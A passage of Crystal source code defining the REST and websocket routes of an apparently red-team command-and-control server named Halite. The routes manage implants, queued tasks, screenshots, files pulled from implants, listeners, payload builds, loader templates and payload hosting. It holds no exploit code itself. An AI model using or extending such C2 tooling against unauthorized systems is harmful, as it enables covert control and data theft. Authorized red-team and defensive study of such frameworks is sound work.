  # cannot drift.
  private def self.register_client_routes
    # Public (no auth): status ONLY — the version and the operator-socket
    # count are deployment internals; unauthenticated clients learn
    # neither. (Authenticated callers read the version from the payload /
    # release metadata.)
    get "/api/v1/health" do |env|
      json(env) do |b|
        b.object do
          b.field "status", "ok"
        end
      end
    end

    # No manual agent creation: agents appear when an implant first checks
    # in with a server-built payload (register_from_payload).
    get "/api/v1/agents" do |env|
      api_write(env, Halite.list_agents)
    end

    get "/api/v1/agents/:id" do |env|
      api_write(env, Halite.get_agent(env.params.url["id"]))
    end

    # Persistent per-agent session state (docs/protocol.md "Session state"):
    # the console transcript, the newest `ps` snapshot, every enum_dir
    # listing and the working directory. The client fetches this the first
    # time it selects an implant, so a reload restores the working view.
    get "/api/v1/agents/:id/session" do |env|
      api_write(env, Halite.get_agent_session(env.params.url["id"]))
    end

    patch "/api/v1/agents/:id" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_agent(env.params.url["id"], body))
    end

    delete "/api/v1/agents/:id" do |env|
      api_write(env, Halite.delete_agent(env.params.url["id"]))
    end

    get "/api/v1/agents/:id/tasks" do |env|
      api_write(env, Halite.list_agent_tasks(
        env.params.url["id"],
        env.params.query["status"]?,
        query_int(env, "limit", 100),
      ))
    end

    post "/api/v1/agents/:id/tasks" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_agent_task(env.params.url["id"], body))
    end

    get "/api/v1/tasks" do |env|
      api_write(env, Halite.list_tasks(
        env.params.query["agent_id"]?,
        env.params.query["status"]?,
        query_int(env, "limit", 100),
      ))
    end

    get "/api/v1/tasks/:id" do |env|
      api_write(env, Halite.get_task(env.params.url["id"].to_i64?))
    end

    # TimeLoops (docs/protocol.md "TimeLoop").
    post "/api/v1/agents/:id/loops" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_loop(env.params.url["id"], body))
    end

    get "/api/v1/loops" do |env|
      api_write(env, Halite.list_loops(
        env.params.query["agent_id"]?,
        env.params.query["status"]?,
        query_int(env, "limit", 100),
      ))
    end

    # Stops an active loop: no further iterations are enqueued. Iterations
    # already enqueued stay in the task queue and still run (they are
    # ordinary task rows by then).
    delete "/api/v1/loops/:id" do |env|
      api_write(env, Halite.delete_loop(env.params.url["id"].to_i64?))
    end

    # Screenshots gallery: every completed screenshot task for one agent,
    # newest first, with the capture (base64) inline.
    get "/api/v1/screenshots" do |env|
      api_write(env, Halite.list_screenshots(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 200),
      ))
    end

    # ------------------------------------------------------------- downloads

    # Files pulled from implants with the `download` task (docs/protocol.md
    # "Downloads"). The list carries metadata only — raw bytes are fetched
    # via /download (a transport-specific stream, below).
    get "/api/v1/downloads" do |env|
      api_write(env, Halite.list_downloads(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 200),
      ))
    end

    get "/api/v1/downloads/:id" do |env|
      api_write(env, Halite.get_download(env.params.url["id"].to_i64?))
    end

    # Streams the stored file. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload/bof download.
    get "/api/v1/downloads/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      download = id ? store.download(id) : nil
      next error(env, 404, "download not found") unless download

      bytes = store.download_bytes(download.id)
      next error(env, 404, "download bytes not found") unless bytes

      # The stored filename is a remote-path basename (free-form); only
      # the Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(download.filename, "download-#{download.id}.bin")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    # ------------------------------------------------------------- listeners

    get "/api/v1/listeners" do |env|
      api_write(env, Halite.list_listeners)
    end

    post "/api/v1/listeners" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_listener(body))
    end

    get "/api/v1/listeners/:id" do |env|
      api_write(env, Halite.get_listener(env.params.url["id"]))
    end

    patch "/api/v1/listeners/:id" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_listener(env.params.url["id"], body))
    end

    delete "/api/v1/listeners/:id" do |env|
      api_write(env, Halite.delete_listener(env.params.url["id"]))
    end

    # Bind-address candidates (docs/protocol.md "Bind addresses"): the
    # server-owned list the client offers when picking a bind address.
    # Auth like every other /api/v1 route (AuthHandler).
    get "/api/v1/bind-addresses" do |env|
      api_write(env, Halite.list_bind_addresses)
    end

    # One-shot payload generation (the listener-first flow): queues the
    # build in a single call. NO agent is created — the agent record
    # appears when an implant first checks in with the payload.
    post "/api/v1/listeners/:id/payloads" do |env|
      # Parse the body first: an unread request body makes the server close
      # the connection after the response, killing keep-alive for the client.
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_payload(env.params.url["id"], body))
    end

    get "/api/v1/payloads" do |env|
      api_write(env, Halite.list_payloads(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 100),
      ))
    end

    get "/api/v1/payloads/:id" do |env|
      api_write(env, Halite.get_payload(env.params.url["id"].to_i64?))
    end

    # Streams the built artifact (exe or the raw pic blob), or a loader
    # template rendered around the blob when ?loader_id= is given. Auth
    # accepts ?token= (see
    # AuthHandler), so scripts can fetch it without a custom header client.
    # The payload-hosting port serves the same bytes (shared helper).
    get "/api/v1/payloads/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      payload = id ? store.payload(id) : nil
      next error(env, 404, "payload not found") unless payload

      # Optional loader_id: render the loader template around the blob
      # instead of streaming the raw artifact (docs/protocol.md "Loaders").
      if (raw_loader = env.params.query["loader_id"]?)
        loader_id = raw_loader.to_i64?
        next error(env, 400, "loader_id must be an integer") unless loader_id
        loader = store.loader(loader_id)
        next error(env, 404, "loader not found") unless loader
        if (err = write_rendered_loader(env, payload, loader))
          next error(env, err[0], err[1])
        end
        next
      end

      if (err = write_payload_artifact(env, payload))
        next error(env, 404, err)
      end
    end

    delete "/api/v1/payloads/:id" do |env|
      api_write(env, Halite.delete_payload(env.params.url["id"].to_i64?))
    end

    # ---------------------------------------------------------------- loaders

    # Editable loader templates (docs/protocol.md "Loaders"): Crinja/Jinja
    # text rendered around a bin payload at download/hosting time.
    get "/api/v1/loaders" do |env|
      api_write(env, Halite.list_loaders)
    end

    post "/api/v1/loaders" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_loader(body))
    end

    # Variables a template can reference (the editor's variable sidebar).
    # Declared before /:id so "variables" is not parsed as an id.
    get "/api/v1/loaders/variables" do |env|
      api_write(env, Halite.loader_template_variables)
    end

    get "/api/v1/loaders/:id" do |env|
      api_write(env, Halite.get_loader(env.params.url["id"].to_i64?))
    end

    put "/api/v1/loaders/:id" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_loader(env.params.url["id"].to_i64?, body))
    end

    delete "/api/v1/loaders/:id" do |env|
      api_write(env, Halite.delete_loader(env.params.url["id"].to_i64?))
    end

    # ---------------------------------------------------------------- bofs

    # Stored COFF object files (docs/protocol.md "BOFs").
    get "/api/v1/bofs" do |env|
      api_write(env, Halite.list_bofs)
    end

    post "/api/v1/bofs" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.upload_bof(body))
    end

    get "/api/v1/bofs/:id" do |env|
      api_write(env, Halite.get_bof(env.params.url["id"].to_i64?))
    end

    # Parsed COFF metadata for the client's info dialog (computed on read).
    get "/api/v1/bofs/:id/info" do |env|
      api_write(env, Halite.get_bof_info(env.params.url["id"].to_i64?))
    end

    # Streams the stored object. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload download.
    get "/api/v1/bofs/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      bof = id ? store.bof(id) : nil
      next error(env, 404, "bof not found") unless bof

      bytes = store.bof_bytes(bof.id)
      next error(env, 404, "bof bytes not found") unless bytes

      # The stored name is free-form (webhook precedent); only the
      # Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(bof.name, "bof-#{bof.id}.obj")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    delete "/api/v1/bofs/:id" do |env|
      api_write(env, Halite.delete_bof(env.params.url["id"].to_i64?))
    end

    # ---------------------------------------------------------------- dotnets

    # Stored .NET executables (docs/protocol.md "Dotnet"). Same surface as
    # the bofs endpoints minus the 1 MiB cap.
    get "/api/v1/dotnets" do |env|
      api_write(env, Halite.list_dotnets)
    end

    post "/api/v1/dotnets" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.upload_dotnet(body))
    end

    get "/api/v1/dotnets/:id" do |env|
      api_write(env, Halite.get_dotnet(env.params.url["id"].to_i64?))
    end

    # Parsed PE metadata for the client's info dialog (computed on read).
    get "/api/v1/dotnets/:id/info" do |env|
      api_write(env, Halite.get_dotnet_info(env.params.url["id"].to_i64?))
    end

    # Streams the stored file. Auth accepts ?token= (see AuthHandler),
    # same fallback as the payload/bof download.
    get "/api/v1/dotnets/:id/download" do |env|
      id = env.params.url["id"].to_i64?
      dotnet = id ? store.dotnet(id) : nil
      next error(env, 404, "dotnet not found") unless dotnet

      bytes = store.dotnet_bytes(dotnet.id)
      next error(env, 404, "dotnet bytes not found") unless bytes

      # The stored name is free-form (webhook precedent); only the
      # Content-Disposition value needs the payload-name charset.
      filename = sanitize_payload_name(dotnet.name, "dotnet-#{dotnet.id}.exe")
      env.response.content_type = "application/octet-stream"
      env.response.headers["Content-Disposition"] =
        %{attachment; filename="#{filename}"}
      env.response.write(bytes)
    end

    delete "/api/v1/dotnets/:id" do |env|
      api_write(env, Halite.delete_dotnet(env.params.url["id"].to_i64?))
    end

    get "/api/v1/events" do |env|
      api_write(env, Halite.list_events(
        env.params.query["agent_id"]?,
        query_int(env, "limit", 100),
      ))
    end

    # ------------------------------------------------------------ auth/users

    # Public (see AuthHandler): exchanges username/password for the
    # account's API key. The key then authenticates every other /api/v1
    # call (Bearer header or ?token= query fallback).
    post "/api/v1/auth/login" do |env|
      ip = client_ip(env)
      # Drain the (optional) request body FIRST: an unread body makes the
      # server close the connection after the response, killing keep-alive
      # for the client (the rate-limit 429 path answers before any other
      # parsing, so it would otherwise poison the next request).
      body = parse_json_body(env)
      # Rate limit BEFORE the expensive work (bcrypt, audit, hub,
      # webhook): see login_rate_limited.
      if login_rate_limited(ip || "?")
        next error(env, 429, "too many login attempts")
      end
      unless body
        next error(env, 400, "invalid JSON body")
      end
      username = body["username"]?.try &.as_s?
      password = body["password"]?.try &.as_s?
      if username && password
        # Bound the bcrypt input before the expensive check.
        if username.bytesize > 256 || password.bytesize > 256
          next error(env, 400, "username and password must be at most 256 bytes")
        end
        if (user = settings.authenticate(username, password))
          # Server-side audit event: shown live in operator Event Logs.
          record_login_event("user_login", user.username, ip)
          json(env) do |b|
            b.object do
              b.field "username", user.username
              b.field "api_key", user.api_key
            end
          end
        else
          record_login_event("user_login_failed", username, ip)
          error(env, 401, "invalid username or password")
        end
      else
        error(env, 400, "username and password are required")
      end
    end

    # Settings users-section management (operator-authenticated). The
    # create response is the only place a user's API key is ever exposed.
    get "/api/v1/settings/users" do |env|
      api_write(env, Halite.list_users)
    end

    post "/api/v1/settings/users" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.add_user(body))
    end

    delete "/api/v1/settings/users/:username" do |env|
      api_write(env, Halite.delete_user(env.params.url["username"]))
    end

    # ------------------------------------------------------------- hosting

    # Payload hosting (docs/protocol.md "Payload hosting"): the second
    # HTTP surface that serves built payloads by id, toggled here. Both
    # responses carry the live socket state (listening / bind_error)
    # alongside the persisted settings.
    get "/api/v1/settings/hosting" do |env|
      api_write(env, Halite.get_hosting)
    end

    patch "/api/v1/settings/hosting" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_hosting(body))
    end

    # ------------------------------------------------------------- webhooks

    # Discord-style event POSTs (docs/protocol.md "Webhooks"). The webhooks
    # table is managed here and (as the authoritative source) by the
    # config file's webhooks: section; delivery itself runs on the
    # WebhookDispatcher fiber, never on these request paths.
    get "/api/v1/settings/webhooks" do |env|
      api_write(env, Halite.list_webhooks)
    end

    post "/api/v1/settings/webhooks" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.create_webhook(body))
    end

    patch "/api/v1/settings/webhooks/:id" do |env|
      body = parse_json_body(env)
      next error(env, 400, "invalid JSON body") unless body
      api_write(env, Halite.update_webhook(env.params.url["id"].to_i64?, body))
    end

    delete "/api/v1/settings/webhooks/:id" do |env|
      api_write(env, Halite.delete_webhook(env.params.url["id"].to_i64?))
    end

    # Delivers one sample payload synchronously (ignores the enabled flag
    # and the events filter — an explicit operator request).
    post "/api/v1/settings/webhooks/:id/test" do |env|
      # Drain an (optional) request body first: an unread body makes the
      # server close the connection, killing keep-alive.
      parse_json_body(env)
      api_write(env, Halite.test_webhook(env.params.url["id"].to_i64?))
    end
  end

  # -------------------------------------------------------------- websocket

  private def self.register_ws_routes
    # Auth is enforced by AuthHandler (Bearer header or ?token= query).
    ws "/api/v1/ws" do |socket, _env|
      hub.add(socket)
      socket.on_close do
        hub.remove(socket)
      end
      socket.on_message do |_message|
        # Client-to-server messages are unused in v1.
      end
    end
  end
end
